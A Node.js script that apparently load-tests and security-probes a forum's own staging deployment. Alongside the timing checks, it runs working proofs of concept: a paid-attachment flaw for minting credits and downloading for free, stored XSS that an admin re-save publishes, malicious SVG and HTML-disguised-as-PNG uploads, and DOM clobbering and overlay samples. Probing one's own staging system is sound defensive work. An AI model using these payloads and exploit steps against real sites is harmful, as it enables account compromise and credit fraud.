// Compendium Note · forum STAGING probe (cn/step0): timings for the core flows + two live PoCs.
// Usage (needs CLOUDFLARE_API_TOKEN for the one D1 promotion step):
//   node scripts/cn/staging-probe.mjs https://forum-staging.<sub>.workers.dev <out.json>
// Test accounts get random passwords that only live in this process; nothing secret is printed.
import { spawnSync } from 'node:child_process';
import { writeFileSync } from 'node:fs';
import { Client, md5, TURNSTILE_DUMMY, ephemeralPassword } from './lib.mjs';

const [base, outFile] = process.argv.slice(2);
const run = Date.now().toString(36);
const log = [];
const step = (name, r, extra = {}) => {
  const row = { step: name, http: r.status, code: r.json?.code, ms: r.ms, ...extra };
  log.push(row);
  console.log(JSON.stringify(row));
  return r;
};
const d1 = (sql) => {
  for (let attempt = 0; attempt < 6; attempt++) {
    const r = spawnSync('npx', ['wrangler', 'd1', 'execute', 'forum-staging-db', '--remote', '-c', 'wrangler.forum-staging.toml', '--json', '--command', sql],
      { cwd: new URL('../../apps/api/', import.meta.url).pathname, encoding: 'utf8', stdio: ['ignore', 'pipe', 'pipe'], env: { ...process.env, WRANGLER_SEND_METRICS: 'false', NODE_USE_ENV_PROXY: '' } });
    try { const j = JSON.parse(r.stdout); if (Array.isArray(j)) return j[0].results; } catch {}
    Atomics.wait(new Int32Array(new SharedArrayBuffer(4)), 0, 0, 15000 * (attempt + 1)); // CF API throttling (code 971)
  }
  throw new Error('d1 failed after retries');
};
const median = (a) => { const s = [...a].sort((x, y) => x - y); return s[Math.floor(s.length / 2)]; };
const PNG = Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==', 'base64');

async function newUser(tag) {
  const c = new Client(base);
  await c.primeCsrf();
  const pw = md5(ephemeralPassword());
  const email = `cn-${tag}-${run}@staging.invalid`;
  const username = `cn${tag}${run}`.slice(0, 16);
  step(`register:${tag}`, await c.req('POST', '/api/auth/register', { email, username, password: pw, turnstileToken: TURNSTILE_DUMMY }));
  return { c, pw, email, username, uid: 0 };
}
async function login(u, label) {
  u.c = new Client(base);
  await u.c.primeCsrf();
  const r = step(label, await u.c.req('POST', '/api/auth/login', { account: u.email, password: u.pw, turnstileToken: TURNSTILE_DUMMY }));
  u.uid = r.json?.data?.uid ?? u.uid;
  return r;
}
async function upload(u, name, bytes, extra = {}) {
  const fd = new FormData();
  fd.set('file', new Blob([bytes]), name);
  fd.set('name', name);
  for (const [k, v] of Object.entries(extra)) fd.set(k, String(v));
  return u.c.req('POST', '/api/attachments', fd);
}
const newThread = async (u, subject, message, attachAids = []) =>
  u.c.req('POST', '/api/threads', { fid: 1, subject, message, doctype: 0, attachAids, turnstileToken: TURNSTILE_DUMMY });

// ---------- accounts
const A = await newUser('adm');   // becomes admin via explicit SQL (the documented way to grant admin)
const B = await newUser('bob');
const C = await newUser('eve');   // 0 credits
d1(`UPDATE bbs_user SET gid = 1 WHERE email = '${A.email}'`);
await login(A, 'login:admin');
log.push({ step: 'admin_at cookie issued on plain login', value: A.c.jar.has('admin_at') });
const loginMs = [];
for (let i = 0; i < 5; i++) loginMs.push((await login(B, `login:bob#${i}`)).ms);
await login(C, 'login:eve');

// ---------- thread / reply
const tMs = [], rMs = [];
let tid = 0;
for (let i = 0; i < 3; i++) {
  const r = step(`thread#${i}`, await newThread(B, `CN probe ${run} #${i}`, `<p>probe ${i}</p>`));
  tid = r.json?.data?.tid ?? tid; tMs.push(r.ms);
}
for (let i = 0; i < 3; i++) rMs.push(step(`reply#${i}`, await B.c.req('POST', `/api/threads/${tid}/posts`, { message: `<p>reply ${i}</p>`, doctype: 0, turnstileToken: TURNSTILE_DUMMY })).ms);
const guest = new Client(base);
const read = step('read thread (guest)', await guest.req('GET', `/api/threads/${tid}`));
const read2 = step('read thread (guest, 2nd)', await guest.req('GET', `/api/threads/${tid}`), {});
log.push({ step: 'edge cache header 2nd read', value: read2.headers.get('x-edge-cache') });

// ---------- image upload
const up = step('upload png', await upload(B, 'probe.png', PNG, { is_image: 1, width: 1, height: 1 }));
const aidImg = up.json?.data?.aid;
const ti = step('thread with image', await newThread(B, `CN image ${run}`, `<p><img src="/api/attachments/${aidImg}/preview"></p>`, [aidImg]));
const pv = step('preview (guest)', await guest.req('GET', `/api/attachments/${aidImg}/preview`));
log.push({ step: 'preview headers', value: Object.fromEntries(['content-type', 'cache-control', 'x-content-type-options', 'content-security-policy', 'content-disposition'].map((h) => [h, pv.headers.get(h)])) });
step('upload fake.png (HTML bytes)', await upload(B, 'fake.png', Buffer.from('<html><script>alert(1)</script>'), { is_image: 1 }));
const svg = step('upload x.svg', await upload(B, 'x.svg', Buffer.from('<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"/>')));
log.push({ step: 'svg stored as', value: svg.json?.data?.filetype });
step('upload x.exe', await upload(B, 'x.exe', Buffer.from('MZ fake')));

// ---------- moderation (admin A)
step('mod: top', await A.c.req('POST', '/api/mod/threads', { tids: [tid], action: 'top', value: 1 }));
step('mod: close', await A.c.req('POST', '/api/mod/threads', { tids: [tid], action: 'close', value: 1 }));
step('reply into closed thread (bob)', await B.c.req('POST', `/api/threads/${tid}/posts`, { message: '<p>x</p>', doctype: 0, turnstileToken: TURNSTILE_DUMMY }));
step('mod: delete thread', await A.c.req('POST', '/api/mod/threads', { tids: [ti.json?.data?.tid], action: 'delete' }));
step('non-admin -> /api/admin/threads', await B.c.req('GET', '/api/admin/threads'));

// ---------- PoC 1: paid attachment -> credit minting + free download
const credits = (uid) => Number(d1(`SELECT credits FROM bbs_user WHERE uid = ${uid}`)[0]?.credits ?? NaN);
const PRICE = 1000000;
const paid = step('PoC1 upload priced attachment', await upload(B, 'paid.zip', Buffer.from('PK paid content'), { credits: PRICE }));
const aidPaid = paid.json?.data?.aid;
step('PoC1 thread with priced attachment', await newThread(B, `CN paid ${run}`, '<p>paid file</p>', [aidPaid]));
const before = { bob: credits(B.uid), eve: credits(C.uid) };
const dl1 = step('PoC1 eve download #1 (0 credits)', await C.c.req('GET', `/api/attachments/${aidPaid}/download`));
const mid = { bob: credits(B.uid), eve: credits(C.uid) };
const dl2 = step('PoC1 eve download #2', await C.c.req('GET', `/api/attachments/${aidPaid}/download`));
const after = { bob: credits(B.uid), eve: credits(C.uid) };
log.push({ step: 'PoC1 result', value: { price: PRICE, before, afterFirst: mid, afterSecond: after, dl1: dl1.json?.message ?? dl1.status, dl2Body: dl2.json ? dl2.json.message : dl2.text.slice(0, 20) } });

// ---------- PoC 2: admin re-save in the admin console publishes the user's raw HTML
const marker = `<img src=x onerror="document.title='CN-STEP0-XSS'">`;
const tx = step('PoC2 bob posts payload', await newThread(B, `CN xss ${run}`, `<p>hello</p>${marker}`));
const xtid = tx.json?.data?.tid;
const fmtOf = async () => { const r = await new Client(base).req('GET', `/api/threads/${xtid}`); return JSON.stringify(r.json).includes('onerror'); };
const beforeFmt = await fmtOf();
const ad = step('PoC2 admin opens edit dialog', await A.c.req('GET', `/api/admin/threads/${xtid}`));
const rawHasPayload = String(ad.json?.data?.message ?? '').includes('onerror');
step('PoC2 admin saves (moves/renames only)', await A.c.req('PUT', `/api/admin/threads/${xtid}`, { subject: `${ad.json?.data?.subject} [checked]`, message: ad.json?.data?.message, doctype: ad.json?.data?.doctype, fid: ad.json?.data?.fid }));
const afterFmt = await fmtOf();
log.push({ step: 'PoC2 result', value: { publicFmtHasOnerrorBefore: beforeFmt, adminDialogRawHasPayload: rawHasPayload, publicFmtHasOnerrorAfter: afterFmt, tid: xtid } });

// ---------- clobber/overlay sample thread for the browser check
const cl = step('clobber+overlay sample', await newThread(B, `CN clobber ${run}`, `<p>clobber</p><img name="createElement" src="data:image/png;base64,AAAA"><span class="fixed inset-0 z-50 bg-white">OVERLAY-CN</span>`));
log.push({ step: 'samples', value: { xssTid: xtid, clobberTid: cl.json?.data?.tid, probeTid: tid } });

const summary = { loginMedianMs: median(loginMs), threadMedianMs: median(tMs), replyMedianMs: median(rMs), readMs: read.ms, read2Ms: read2.ms, uploadMs: up.ms };
log.push({ step: 'summary', value: summary });
console.log(JSON.stringify(summary));
writeFileSync(outFile, JSON.stringify(log, null, 1));
